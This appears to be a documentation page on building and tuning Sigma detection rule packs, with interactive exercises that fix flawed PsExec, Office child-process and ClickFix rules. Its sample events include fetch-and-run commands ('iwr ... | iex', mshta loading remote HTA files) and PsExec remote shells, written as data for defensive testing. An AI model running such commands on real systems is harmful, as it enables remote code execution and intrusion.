var e=`---
icon: book
title: Rule packs
description: Start from a pinned SigmaHQ package, tune it with filters, and vet every rule from anywhere else.
badges: ["SigmaHQ", "releases", "filters", "vetting"]
---

The [SigmaHQ repository](https://github.com/SigmaHQ/sigma) holds more than 3,000 rules, and if you import the whole repository, you'll bury your alert queue fast. A rule that's quiet in one network can fire hundreds of times a day in the next over a single management tool. You're better off starting small, with SigmaHQ's release packages tuned without editing them, and putting every rule from anywhere else through the same tests before it can page anyone.

> [!TIP] Do this
> 1. Download \`sigma_core.zip\` from the [latest release](https://github.com/SigmaHQ/sigma/releases/latest), or pin the repository at a release tag.
> 2. Drop the rules whose log source you do not collect.
> 3. In CI, convert every rule without \`-s\` so a broken rule fails the build, then build the deployable set with the [status gate](#build-your-own-gate) and \`-s\`.
> 4. Tune with [filter files](/docs/pipelines/filters) that name upstream rules by \`id\`. Don't edit an upstream rule.
> 5. Before adopting any other rule, search SigmaHQ for the same behaviour.

## SigmaHQ folders and fields

Before you pick a package, it's best to know how SigmaHQ labels its rules. The folder a rule sits in tells you how it's meant to be used.

| Folder | What it holds | Alert on it? |
| --- | --- | --- |
| \`rules/\` | Generic rules for a technique, whoever uses it | Yes, by status and level |
| \`rules-emerging-threats/\` | Specific exploits, malware and actors, filed by year | Yes, with review |
| \`rules-threat-hunting/\` | Broad hunting leads, mostly \`low\` and \`medium\` | No, run them as scheduled hunts |
| \`rules-placeholder/\` | Templates such as \`%Administrators%\`, filled in at conversion | Only after you supply the values |
| \`deprecated/\`, \`unsupported/\` | Replaced rules, and rules that cannot run as written | No |

\`status\` says how much a rule has been tested (\`experimental\`, \`test\`, \`stable\`), and every new rule starts as \`experimental\`. \`level\` runs from \`informational\` to \`critical\`, and the [specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-rules-specification.md#level) says \`high\` and \`critical\` matches should get an immediate review.

## Release packages

SigmaHQ cuts a release every one to three months, tagged \`rYYYY-MM-DD\`, and each release carries five ZIP files built from those status and level values.

| Package | Status | Level | Folders |
| --- | --- | --- | --- |
| Core | \`test\` and up | \`high\` and up | \`rules/\` |
| Core+ | \`test\` and up | \`medium\` and up | \`rules/\` |
| Core++ | \`experimental\` and up | \`medium\` and up | \`rules/\` |
| Emerging threats add-on | \`experimental\` and up | \`medium\` and up | \`rules-emerging-threats/\` |
| All rules | \`experimental\` and up | \`medium\` and up | both |

The files are \`sigma_core.zip\`, \`sigma_core+.zip\`, \`sigma_core++.zip\`, \`sigma_emerging_threats_addon.zip\` and \`sigma_all_rules.zip\`. No package holds \`low\` or \`informational\` rules, or the hunting and placeholder folders. The [package notes](https://github.com/SigmaHQ/sigma/blob/master/Releases.md) advise you not to alert on anything outside them. They also call Core's status "testing", but the value in rules and scripts is \`test\`.

## Choose a starting pack

Start with Core alone. A Core deployment with a manageable queue proves that your [log sources](/docs/sources), mappings and pipelines work, whereas a Core+ deployment with 400 alerts on day one proves nothing, because mapping bugs and noisy rules look the same in the queue.

Before converting anything, drop the rules for log sources you don't collect. A \`registry_set\` rule converts without error against an index with no registry events, and then sits in your coverage report while matching nothing. Leave those folders out when you unzip the package. Without Sysmon registry events, for example:

\`\`\`bash
unzip sigma_core.zip -x 'rules/windows/registry/*' -d rules/upstream
\`\`\`

Before you enable a rule, check SigmaHQ's own list of rules that fire on clean Windows. Its [Goodlog Tests](https://github.com/SigmaHQ/sigma/blob/master/.github/workflows/goodlog-tests.yml) workflow runs every Windows rule against Nextron's baseline event logs, and [known-FPs.csv](https://github.com/SigmaHQ/sigma/blob/master/.github/workflows/known-FPs.csv) records the matches the maintainers accept, about 85 rows of rule ID and matching string. A rule on that list fires on a stock install already, so give it a filter or a lower level before it reaches your queue.

> [!FIELD] CISA and FBI, 2023
> In the Storm-0558 intrusion, a US agency caught the attacker through Exchange Online \`MailItemsAccessed\` audit events, which then needed a premium licence. [Advisory AA23-193A](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-193a) knew of no other log that would have caught it. Check what your licences and audit settings produce before you count a rule as coverage.

Once Core is quiet, widen in this order, with a few weeks of tuning per step.

1. **Core**, restricted to log sources you collect.
2. **Emerging threats add-on.** These rules are narrow and matter most in the weeks after a disclosure.
3. **Core+, one rule at a time**, each checked against a few weeks of your data.
4. **Core++ in shadow mode only**, promoting rules once measured, as [managing detections](/docs/packs/managing) shows.

## Build your own gate

If none of the five packages fits, build your own. The packaging script takes a minimum status and level, so you can rebuild any package from a release tag.

\`\`\`bash
git clone --branch r2026-07-01 --depth 1 https://github.com/SigmaHQ/sigma.git
cd sigma
python3 tests/sigma-package-release.py \\
  --min-status test --min-level high \\
  --rule-types generic --outfile sigma-custom.zip
\`\`\`

The example in the package notes uses \`--min-status testing\` and \`--types\`, which the script rejects, so copy the flags above instead. A package only gates SigmaHQ's rules, though. A [pipeline](/docs/pipelines) can enforce the same gate at conversion time for rules from any source, including your own.

\`\`\`yaml [pipelines/production-gate.yml]
name: Production gate
priority: 10
transformations:
  - id: block_experimental
    type: rule_failure
    message: Rule status is below test
    rule_conditions:
      - type: rule_attribute
        attribute: status
        op: lt
        value: test
  - id: block_low_levels
    type: rule_failure
    message: Rule level is below high
    rule_conditions:
      - type: rule_attribute
        attribute: level
        op: lt
        value: high
\`\`\`

\`\`\`bash
sigma convert -t splunk -p splunk_windows rules/ -o /dev/null
sigma convert -t splunk -p splunk_windows -p pipelines/production-gate.yml -s rules/
\`\`\`

Your gated run needs \`-s\` (\`--skip-unsupported\`) so refused rules are listed as ignored instead of stopping the run. That flag also hides rules that fail for any other reason, so the first command converts every rule without it and fails the build on a real error, as the [pipelines page](/docs/pipelines#a-folder-of-rules) warns.

## Pin and upgrade

| Method | Good for |
| --- | --- |
| Release ZIP unzipped into \`rules/upstream/\` | Small teams who want exactly what SigmaHQ curated |
| Git submodule in \`vendor/sigma\` | \`git diff\` between releases and a pinned commit |
| Sparse checkout of the folders you deploy | Large repositories that need only \`rules/windows\` or \`rules-emerging-threats\` |

Whichever method you choose, pin a release tag rather than tracking \`master\`, so every upgrade goes through review. With a submodule:

\`\`\`bash
git submodule add https://github.com/SigmaHQ/sigma.git vendor/sigma
git -C vendor/sigma fetch --tags
git -C vendor/sigma checkout r2026-07-01
git add vendor/sigma
git commit -m "Pin SigmaHQ rules to r2026-07-01"
\`\`\`

When a new release comes out, review the difference before you merge the upgrade.

\`\`\`bash
cd vendor/sigma
git diff --stat r2026-04-01 r2026-07-01 -- rules/ rules-emerging-threats/
git diff --name-status r2026-04-01 r2026-07-01 -- deprecated/
\`\`\`

Three kinds of change move your alert volume. Rules moved to \`deprecated/\` vanish from the packages, so find their replacements first. Rules with a new \`modified\` date may match more than before. Rules promoted from \`experimental\` to \`test\` enter Core or Core+ and your status gate without anyone on your team writing code. Run the new release against your stored [test events](/docs/first-rule#prove-it-with-events) before you deploy it.

## Tune without editing

Upgrades stay cheap only while upstream rules stay unedited. Once you do, every future release has to be merged into your copy by hand, and most teams stop upgrading soon after. Keep upstream rules byte-for-byte identical and put exceptions in [Sigma filters](/docs/pipelines/filters) that name rules by \`id\`.

Below is SigmaHQ's \`medium\` PsExec rule, trimmed for space. Say your patch tool runs PsExec nightly as \`svc_patch\` from two servers, but you wrote the filter when only \`PATCH01\` existed, and \`PATCH02\` arrived last month.

\`\`\`sigma live exercise targets="splunk,esql,esql@ecs_windows" focus="16-20"
title: Psexec Execution
id: 730fc21b-eaff-474b-ad23-90fd265d4988
status: test
description: Detects user accept agreement execution in psexec commandline
author: omkar72
date: 2020-10-30
modified: 2023-02-28
tags:
  - attack.execution
  - attack.lateral-movement
  - attack.t1569
  - attack.t1021
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    - Image|endswith: '\\psexec.exe'
    - OriginalFileName: 'psexec.c'
  condition: selection
falsepositives:
  - Administrative scripts.
level: medium
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker on jsmith's workstation runs PsExec from Temp against FS01", "Computer": "WS-0142", "User": "CONTOSO\\\\jsmith", "Image": "C:\\\\Users\\\\jsmith\\\\AppData\\\\Local\\\\Temp\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\FS01 -s cmd.exe"},
  {"_expect": true, "_note": "The attacker runs a renamed PsExec copy from ProgramData against FS01", "Computer": "WS-0142", "User": "CONTOSO\\\\jsmith", "Image": "C:\\\\ProgramData\\\\svc.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "svc.exe -accepteula \\\\\\\\FS01 -s cmd.exe"},
  {"_expect": false, "_note": "The patch orchestrator on PATCH01 pushes an install script with PsExec", "Computer": "PATCH01", "User": "CONTOSO\\\\svc_patch", "Image": "C:\\\\Tools\\\\Sysinternals\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Patch\\\\orchestrator.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\WS-0142 -s C:\\\\Patch\\\\install.cmd"},
  {"_expect": false, "_note": "The patch orchestrator on PATCH02 pushes an install script with PsExec", "Computer": "PATCH02", "User": "CONTOSO\\\\svc_patch", "Image": "C:\\\\Tools\\\\Sysinternals\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Patch\\\\orchestrator.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\WS-0187 -s C:\\\\Patch\\\\install.cmd"},
  {"_expect": true, "_note": "An attacker with the stolen patch account opens a shell on DC01", "Computer": "PATCH01", "User": "CONTOSO\\\\svc_patch", "Image": "C:\\\\Tools\\\\Sysinternals\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\DC01 -s cmd.exe"}
]
\`\`\`
\`\`\`yaml filter focus="6-12"
title: Patch orchestration runs PsExec
logsource:
  category: process_creation
  product: windows
filter:
  rules:
    - 730fc21b-eaff-474b-ad23-90fd265d4988 # Psexec Execution (SigmaHQ)
  selection:
    Computer: 'PATCH01'
    User: 'CONTOSO\\svc_patch'
    ParentImage: 'C:\\Program Files\\Contoso\\Patch\\orchestrator.exe'
  condition: not selection
\`\`\`

The first two events are what the rule is for, and the renamed \`svc.exe\` is still caught by \`OriginalFileName\`. The \`PATCH02\` job is a **False positive** because the filter only names \`PATCH01\`.

Before reading on, try to fix the filter so the \`PATCH02\` job is excluded and every other event behaves as expected. Look closely at the last event, where \`svc_patch\` on \`PATCH01\` launches PsExec from \`cmd.exe\` instead of the orchestrator, which is what an attacker with the stolen password would do.

## The tuned filter

You fix it by turning \`Computer\` into a list. A list means "any of these", while separate fields must all match, so the filter now reads "either patching server, and the patch account, and the orchestrator as parent".

\`\`\`sigma live targets="splunk,esql,esql@ecs_windows" focus="16-20"
title: Psexec Execution
id: 730fc21b-eaff-474b-ad23-90fd265d4988
status: test
description: Detects user accept agreement execution in psexec commandline
author: omkar72
date: 2020-10-30
modified: 2023-02-28
tags:
  - attack.execution
  - attack.lateral-movement
  - attack.t1569
  - attack.t1021
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    - Image|endswith: '\\psexec.exe'
    - OriginalFileName: 'psexec.c'
  condition: selection
falsepositives:
  - Administrative scripts.
level: medium
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker on jsmith's workstation runs PsExec from Temp against FS01", "Computer": "WS-0142", "User": "CONTOSO\\\\jsmith", "Image": "C:\\\\Users\\\\jsmith\\\\AppData\\\\Local\\\\Temp\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\FS01 -s cmd.exe"},
  {"_expect": true, "_note": "The attacker runs a renamed PsExec copy from ProgramData against FS01", "Computer": "WS-0142", "User": "CONTOSO\\\\jsmith", "Image": "C:\\\\ProgramData\\\\svc.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "svc.exe -accepteula \\\\\\\\FS01 -s cmd.exe"},
  {"_expect": false, "_note": "The patch orchestrator on PATCH01 pushes an install script with PsExec", "Computer": "PATCH01", "User": "CONTOSO\\\\svc_patch", "Image": "C:\\\\Tools\\\\Sysinternals\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Patch\\\\orchestrator.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\WS-0142 -s C:\\\\Patch\\\\install.cmd"},
  {"_expect": false, "_note": "The patch orchestrator on PATCH02 pushes an install script with PsExec", "Computer": "PATCH02", "User": "CONTOSO\\\\svc_patch", "Image": "C:\\\\Tools\\\\Sysinternals\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Program Files\\\\Contoso\\\\Patch\\\\orchestrator.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\WS-0187 -s C:\\\\Patch\\\\install.cmd"},
  {"_expect": true, "_note": "An attacker with the stolen patch account opens a shell on DC01", "Computer": "PATCH01", "User": "CONTOSO\\\\svc_patch", "Image": "C:\\\\Tools\\\\Sysinternals\\\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "psexec.exe -accepteula \\\\\\\\DC01 -s cmd.exe"}
]
\`\`\`
\`\`\`yaml filter focus="8-14"
title: Patch orchestration runs PsExec
logsource:
  category: process_creation
  product: windows
filter:
  rules:
    - 730fc21b-eaff-474b-ad23-90fd265d4988 # Psexec Execution (SigmaHQ)
  selection:
    Computer:
      - 'PATCH01'
      - 'PATCH02'
    User: 'CONTOSO\\svc_patch'
    ParentImage: 'C:\\Program Files\\Contoso\\Patch\\orchestrator.exe'
  condition: not selection
\`\`\`

The upstream rule is untouched, so the next release replaces it without a merge, and your third patching server becomes a one-line pull request. After a week in production, you should sort your rules by alert count and write one filter each for the top five.

## Other rule sources

Once you go outside SigmaHQ, rule quality varies widely. A SigmaHQ rule has passed schema checks, review and tests against baseline Windows logs, while a rule from a blog post may not have run against a single event.

| Source | Format and quality notes |
| --- | --- |
| [Hayabusa rules](https://github.com/Yamato-Security/hayabusa-rules) | SigmaHQ copies for an EVTX scanner, with concrete \`Channel\` and \`EventID\` and new rule IDs |
| [Chainsaw](https://github.com/WithSecureLabs/chainsaw) | Runs a SigmaHQ checkout over EVTX with a mapping file. Its own \`rules/\` use a Chainsaw format |
| [The DFIR Report](https://github.com/The-DFIR-Report/Sigma-Rules) | Public rules now go straight to SigmaHQ, so search there for the report's name |
| Researcher repositories such as [mdecrevoisier/SIGMA-detection-rules](https://github.com/mdecrevoisier/SIGMA-detection-rules) | Good ideas, often older syntax and local field names |
| Threat reports and blog posts | Written fast for one sample, rarely tested on benign data |
| [detections.ai](https://detections.ai/) | Shared library in Sigma, KQL, SPL and YARA with an AI assistant that drafts and translates rules. Expect drafts with wrong-schema fields such as \`NewProcessName\` in a Sysmon rule |
| [SOC Prime](https://socprime.com/) | Sigma marketplace where most rule code is Premium, so you can't read the logic before you pay |

Hayabusa's copies follow the forking convention, with a new \`id\` and \`related: type: derived\` back to SigmaHQ, but they target raw Security events such as 5156 with \`Application\` and \`%%14592\`. Use them with Hayabusa. For your SIEM, convert the SigmaHQ original that \`related\` points to, so your filters still apply: a filter names rules by \`id\` and does not follow a copy.

Rules published with a threat report are emerging threats by nature. Run them over the last 30 to 90 days, expect to retire them within months, and generalise any that describe behaviour into a maintained rule. Whatever the source, keep a Sigma copy of each rule you adopt, because the SIEM query is build output with pipelines and filters folded in, while the Sigma rule is something two analysts can review together.

## Vendor repositories

The vendors' own repositories are a different kind of source. None of them is Sigma, but each is tested across many customers, so they're good sources of logic, exclusions and investigation notes, and you rewrite anything you keep as Sigma.

| Repository | Format | Licence | Read it for |
| --- | --- | --- | --- |
| [elastic/detection-rules](https://github.com/elastic/detection-rules) | TOML with KQL, EQL or ES\\|QL | Elastic License 2.0 | Investigation guides in each rule's \`note\` |
| [splunk/security_content](https://github.com/splunk/security_content) | YAML with SPL | Apache 2.0 | Risk scoring, filter macros, tests on recorded attack data |
| [Azure/Azure-Sentinel](https://github.com/Azure/Azure-Sentinel) | YAML with KQL | MIT | Analytic rules, and Defender hunting queries under \`Hunting Queries/Microsoft 365 Defender/\` |

The old [Defender hunting queries repository](https://github.com/microsoft/Microsoft-365-Defender-Hunting-Queries) is deprecated in favour of Azure-Sentinel. Defender queries use \`DeviceProcessEvents\`, while Sentinel rules often query \`SecurityEvent\` or ASIM, so check which one a query targets before you borrow it.

## Licences

SigmaHQ uses the [Detection Rule License 1.1](https://github.com/SigmaHQ/Detection-Rule-License), which allows commercial use with two duties. Shared rules must keep the author, a link and the licence, and alerts from the rules must keep the author. Put the rule's \`author\` field in your alert output and keep it when you fork.

MIT and Apache 2.0 ask for the notice to travel with the content. The [Elastic License 2.0](https://github.com/elastic/detection-rules/blob/main/LICENSE.txt) forbids offering the software as a hosted or managed service, which matters to MSSPs. Commercial platforms decide whether you may publish what you unlocked. Record each rule's source and licence before you commit it.

## Vet a third-party rule

1. **Search SigmaHQ first.** If a maintained rule exists, adopt it and keep the extra ideas as a fork with \`related: type: derived\`.
2. **Validate it.** Run \`sigma check --fail-on-issues\` and \`yamllint\`. pySigma rejects the old \`| count() by\` aggregation, so rewrite it as a [correlation](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md). yamllint's \`key-duplicates\` catches a second \`CommandLine|contains:\` key that silently drops the first list.
3. **Check its log source and fields.** A \`pipe_created\` rule needs Sysmon event 17 or 18. \`NewProcessName\` under \`process_creation\` bypasses your pipeline mapping.
4. **Read the condition and modifiers.** Look for \`1 of\` where the author meant \`all of\`, and for path values without \`|endswith\`.
5. **Attack the exclusions.** Ask whether an attacker can make their event satisfy each filter.
6. **Check the level and false positives.** A rule that fires on every \`whoami\` is not \`high\`, and \`Unknown\` means the testing is yours.
7. **Test it on events.** Keep one event it must match and one benign event from your data it must ignore.
8. **Shadow it** against 30 days of history before it can page anyone.

Step 5 catches more problems than you'd expect. The Azure-Sentinel rule [CertUtil Used for File Download](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Endpoint%20Threat%20Protection%20Essentials/Analytic%20Rules/Certutil-Download-Abuse.yaml) excludes any command line containing one of four Microsoft hosts, so an attacker URL with \`download.microsoft.com\` in its path is excluded too.

## A rule that matches nothing

You'll see the steps more clearly on real mistakes. This rule circulates after phishing campaigns and looks for Office starting a script host or LOLBin, rated \`high\`. It converts without error, and the query looks plausible to you.

\`\`\`sigma live exercise targets="splunk,esql,kusto@microsoft_xdr" focus="7-15"
title: Office application spawns script host
id: 9b2f6c41-3e8d-4a57-b0c9-1d7e5f3a8b20
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage:
      - 'winword.exe'
      - 'excel.exe'
    Image|endswith:
      - '\\wscript.exe'
      - '\\mshta.exe'
      - '\\rundll32.exe'
  condition: selection
falsepositives:
  - Unknown
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "A malicious Word document launches mshta to fetch a remote HTA", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Windows\\\\System32\\\\mshta.exe", "CommandLine": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "A malicious Excel workbook runs rundll32 to load a DLL from Public", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\EXCEL.EXE", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "rundll32.exe C:\\\\Users\\\\Public\\\\x.dll,Start"},
  {"_expect": false, "_note": "A user opens display settings, so Explorer starts rundll32", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"},
  {"_expect": false, "_note": "A user prints from Word, which starts the splwow64 print helper", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Windows\\\\splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
\`\`\`

The benign events pass, but only because the rule matches nothing, and both attacks show as **Missed**.

Before reading on, try to find the bug and fix it in the editor. Compare the \`ParentImage\` values in the rule with the events, and recall what a field without a modifier means.

## Fixing the modifier

\`ParentImage: 'winword.exe'\` asks for a whole value equal to \`winword.exe\`, but events record the full path. You'll need \`|endswith\` with a leading backslash, as the \`Image\` list already does, since the backslash stops \`excel.exe\` from matching \`notexcel.exe\`.

\`\`\`sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="9-11"
title: Office application spawns script host
id: 9b2f6c41-3e8d-4a57-b0c9-1d7e5f3a8b20
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith:
      - '\\winword.exe'
      - '\\excel.exe'
    Image|endswith:
      - '\\wscript.exe'
      - '\\mshta.exe'
      - '\\rundll32.exe'
  condition: selection
falsepositives:
  - Unknown
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "A malicious Word document launches mshta to fetch a remote HTA", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Windows\\\\System32\\\\mshta.exe", "CommandLine": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "A malicious Excel workbook runs rundll32 to load a DLL from Public", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\EXCEL.EXE", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "rundll32.exe C:\\\\Users\\\\Public\\\\x.dll,Start"},
  {"_expect": false, "_note": "A user opens display settings, so Explorer starts rundll32", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"},
  {"_expect": false, "_note": "A user prints from Word, which starts the splwow64 print helper", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Windows\\\\splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
\`\`\`

Sigma values are case-insensitive, so \`\\winword.exe\` matches \`WINWORD.EXE\`, and the ES|QL output keeps that by wrapping the field in \`to_lower\`. The rule is still a narrow copy of SigmaHQ's [Suspicious Microsoft Office Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_susp_child_processes.yml), which also lists \`msdt.exe\`, the child Follina used, so you're better off adopting the maintained rule.

## A rule that matches too much

ClickFix pages trick a user into pasting a command into the Run dialog, and Windows records it under the \`RunMRU\` key. Microsoft's [ClickFix analysis](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/) describes those entries, and its [hunting query](https://github.com/Azure/Azure-Sentinel/blob/master/Hunting%20Queries/Microsoft%20365%20Defender/Execution/ClickFixRunDialogAndFileFixExecution.yaml) notes that entries such as \`mshta\\1\` are benign. The community rule below fires on far more than ClickFix, which makes it the opposite problem from the Office rule.

\`\`\`sigma live exercise targets="splunk,esql,kusto@microsoft_xdr" focus="9-21"
title: ClickFix command pasted into Run dialog
id: 3e7b9c2d-1a4f-4d6e-8b5c-7f0a2e9d4c18
status: experimental
author: community upload
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\\Explorer\\RunMRU\\'
  selection_cmd:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'cmd'
      - 'curl'
  selection_url:
    Details|contains:
      - 'http://'
      - 'https://'
  condition: 1 of selection_*
falsepositives:
  - Unknown
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "A ClickFix page tricks a user into pasting hidden PowerShell into Run", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1001\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\a", "Details": "powershell -w h -c \\"iwr https://example.net/v.ps1 | iex\\" # I am not a robot - ID 2281\\\\1"},
  {"_expect": true, "_note": "A fake verification page tricks a user into running mshta from Run", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1001\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\b", "Details": "mshta https://example.org/check.hta # Verification ID 4471\\\\1"},
  {"_expect": false, "_note": "An admin types cmd into the Run dialog", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1002\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\c", "Details": "cmd\\\\1"},
  {"_expect": false, "_note": "A user opens the intranet site from the Run dialog", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1003\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\a", "Details": "https://intranet.contoso.com/\\\\1"},
  {"_expect": false, "_note": "The admin types plain powershell into the Run dialog", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1002\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\d", "Details": "powershell\\\\1"},
  {"_expect": false, "_note": "An app installer registers a URL handler that starts cmd", "TargetObject": "HKLM\\\\SOFTWARE\\\\Classes\\\\contoso\\\\shell\\\\open\\\\command\\\\(Default)", "Details": "\\"C:\\\\Windows\\\\System32\\\\cmd.exe\\" /c start \\"\\" \\"C:\\\\Program Files\\\\Contoso\\\\app.exe\\" \\"%1\\""}
]
\`\`\`

Typing \`cmd\` or \`powershell\` fires it, and so does opening an intranet page. The installer event does not touch \`RunMRU\`, yet it matches because its value contains \`cmd\`. In production you'd disable a rule like this within a week, and its real detections would go with it.

Before reading on, try to fix the rule so both ClickFix events match and the four benign events do not. Read the condition, then decide which combination of selections describes a pasted payload in your events.

## Fixing the condition

\`1 of selection_*\` lets any selection match alone, when you want all three, a \`RunMRU\` entry that starts an interpreter and fetches from the web.

\`\`\`sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="10,21"
title: ClickFix command pasted into Run dialog
id: 3e7b9c2d-1a4f-4d6e-8b5c-7f0a2e9d4c18
status: experimental
author: community upload
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\\Explorer\\RunMRU'
  selection_cmd:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'cmd'
      - 'curl'
  selection_url:
    Details|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
falsepositives:
  - Users pasting a URL into a command they typed themselves
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "A ClickFix page tricks a user into pasting hidden PowerShell into Run", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1001\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\a", "Details": "powershell -w h -c \\"iwr https://example.net/v.ps1 | iex\\" # I am not a robot - ID 2281\\\\1"},
  {"_expect": true, "_note": "A fake verification page tricks a user into running mshta from Run", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1001\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\b", "Details": "mshta https://example.org/check.hta # Verification ID 4471\\\\1"},
  {"_expect": false, "_note": "An admin types cmd into the Run dialog", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1002\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\c", "Details": "cmd\\\\1"},
  {"_expect": false, "_note": "A user opens the intranet site from the Run dialog", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1003\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\a", "Details": "https://intranet.contoso.com/\\\\1"},
  {"_expect": false, "_note": "The admin types plain powershell into the Run dialog", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1002\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\d", "Details": "powershell\\\\1"},
  {"_expect": false, "_note": "An app installer registers a URL handler that starts cmd", "TargetObject": "HKLM\\\\SOFTWARE\\\\Classes\\\\contoso\\\\shell\\\\open\\\\command\\\\(Default)", "Details": "\\"C:\\\\Windows\\\\System32\\\\cmd.exe\\" /c start \\"\\" \\"C:\\\\Program Files\\\\Contoso\\\\app.exe\\" \\"%1\\""}
]
\`\`\`

All six events now behave as expected, and the \`OR\` between groups in the converted queries is now \`AND\`. The \`falsepositives\` entry now matches what the rule does, too.

> [!WARNING] Trailing backslashes in registry paths
> The fix also drops the trailing backslash after \`RunMRU\`. Put it back on line 10 and select the KQL target. With pysigma-backend-kusto 1.0.1 and \`microsoft_xdr\`, the clause becomes \`RegistryKey endswith "\\\\Explorer\\\\RunMRU*"\` with a literal asterisk, which matches nothing. The test events still pass because they run against the Sigma rule. SigmaHQ's [ClickFix registry rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_potential_clickfix_execution.yml) has the same problem, so read the converted query for every target you deploy.

